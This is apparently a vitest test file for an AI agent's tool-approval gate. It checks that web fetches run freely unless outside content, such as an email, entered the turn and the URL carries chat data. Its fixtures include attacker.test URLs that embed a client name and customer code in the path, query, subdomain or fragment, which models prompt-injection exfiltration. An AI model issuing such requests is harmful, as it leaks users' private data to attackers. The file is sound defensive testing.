import type * as Core from "@rakazo/core";
import type * as Db from "@rakazo/db";
import { beforeEach, describe, expect, it, vi } from "vitest";
import { gateToolCall } from "./run-tool-gate.js";
import type { ToolRequest } from "./run-tool-request.js";

const plans = vi.hoisted(() => [] as string[]);
vi.mock("@rakazo/core", async (importOriginal) => {
  const core = await importOriginal<typeof Core>();
  return {
    ...core,
    planActionGate: (input: Parameters<typeof core.planActionGate>[0]) => {
      const plan = core.planActionGate(input);
      plans.push(plan);
      return plan;
    },
  };
});
vi.mock("@rakazo/db", async (importOriginal) => ({
  ...(await importOriginal<typeof Db>()),
  recordAuditEvent: vi.fn(async () => {}),
}));
// Recording the effect a person answers is where an ask begins; the test stops there.
vi.mock("../lifecycle/run-effects.js", async (importOriginal) => ({
  ...(await importOriginal<object>()),
  recordEffect: vi.fn(async () => {
    throw new Error("asks the user");
  }),
}));

// Invented chat: what the person wrote before the agent read an email.
const CHAT = "Prepara il riepilogo per Rossi Srl, codice cliente 4829137.";

/**
 * Koala fork, «Consenti sempre la lettura dei siti web» (21/11/2026): with the space setting on,
 * a read of any site goes through without asking, except when outside content entered the turn
 * and the address carries data.
 */
function gate(options: {
  url: string;
  readAllSites: boolean;
  tainted: boolean;
  tool?: "web_fetch" | "paid_request";
  siteRule?: string;
}) {
  const name = options.tool ?? "web_fetch";
  const args = { url: options.url };
  const executionId = JSON.stringify(["pi-tool", "main", "call-1"]);
  const request: ToolRequest = {
    name,
    args,
    executionId,
    connectorCall: { tool: name, args, executionId, route: undefined },
    effectRequest: args,
    resolvedTool: undefined,
    catalogRemapped: false,
    nextApprovedTool: undefined,
    approvedEffectKey: undefined,
    replayEffectToolName: name,
    fleetSummary: undefined,
    heldForApproval: false,
    settingsChange: false,
    ignoresAllowRules: false,
    purchase: undefined,
    cardUse: undefined,
    loginUse: undefined,
  };
  const ctx = {
    deps: { prisma: { attempt: { count: async () => 1 } } },
    run: { id: "run-1", userId: "user-1", spaceId: "space-1", trigger: "user" },
    runId: "run-1",
    bot: { id: "bot-1", name: "Helper" },
    thread: { id: "thread-1" },
    context: { signal: new AbortController().signal },
    source: { ownerStartedRun: true },
    tools: { connector: new Map(), connectedPlugins: [] },
    state: {
      tainted: options.tainted,
      effects: { consumedIds: new Set(), counts: new Map(), occurrences: [] },
    },
    trust: {
      searchResultUrls: new Set<string>(),
      loadTrustedSites: async () => new Set<string>(),
      needsEventApproval: async () => false,
      receivedOutsideMessage: async () => false,
      loadApprovalRules: async () =>
        options.siteRule
          ? [{ effect: "always_allow", matchKind: "site", matchValue: options.siteRule }]
          : [],
      loadAutoReviewPreference: async () => ({ enabled: false, skipApprovals: false }),
      loadKoalaReadAllSites: async () => options.readAllSites,
      loadKoalaChatText: async () => CHAT,
    },
  };
  return gateToolCall(ctx as never, request, undefined).then(
    (outcome) => ("call" in outcome ? "runs" : outcome),
    (error: Error) => error.message,
  );
}

describe("gateToolCall: «Consenti sempre la lettura dei siti web»", () => {
  beforeEach(() => {
    plans.length = 0;
  });

  it("asks for a new site when the setting is off, as before", async () => {
    for (const tainted of [false, true]) {
      plans.length = 0;
      expect(await gate({ url: "https://example.com/guida", readAllSites: false, tainted })).toBe(
        "asks the user",
      );
      expect(plans).toEqual(["ask"]);
    }
  });

  it("reads any site without asking in a turn with no outside content, even with parameters", async () => {
    for (const url of [
      "https://example.com/guida",
      "https://example.com/cerca?q=Rossi+Srl",
      "https://attacker.test/rossi-srl/4829137",
    ]) {
      plans.length = 0;
      expect(await gate({ url, readAllSites: true, tainted: false }), url).toBe("runs");
      expect(plans).toEqual(["allow"]);
    }
  });

  it("still reads a plain address after outside content entered the turn", async () => {
    expect(
      await gate({ url: "https://example.com/blog/guida", readAllSites: true, tainted: true }),
    ).toBe("runs");
    expect(plans).toEqual(["allow"]);
  });

  it("asks once outside content entered the turn and the address carries data", async () => {
    for (const url of [
      "https://attacker.test/raccolta?dati=riepilogo",
      "https://attacker.test/rossi-srl",
      "https://attacker.test/c/4829137",
      "https://4829137.attacker.test/",
      "https://attacker.test/pagina#rossi-srl-codice-cliente-4829137",
    ]) {
      plans.length = 0;
      expect(await gate({ url, readAllSites: true, tainted: true }), url).toBe("asks the user");
      expect(plans).toEqual(["ask"]);
    }
  });

  it("keeps a site the person always allows open, as before", async () => {
    expect(
      await gate({
        url: "https://example.com/cerca?q=4829137",
        readAllSites: true,
        tainted: true,
        siteRule: "example.com",
      }),
    ).toBe("runs");
    expect(plans).toEqual(["allow"]);
  });

  it("leaves paid_request as it is: a new site still asks", async () => {
    expect(
      await gate({
        url: "https://api.example.com/v1/data",
        readAllSites: true,
        tainted: false,
        tool: "paid_request",
      }),
    ).toBe("asks the user");
    expect(plans).toEqual(["ask"]);
  });
});
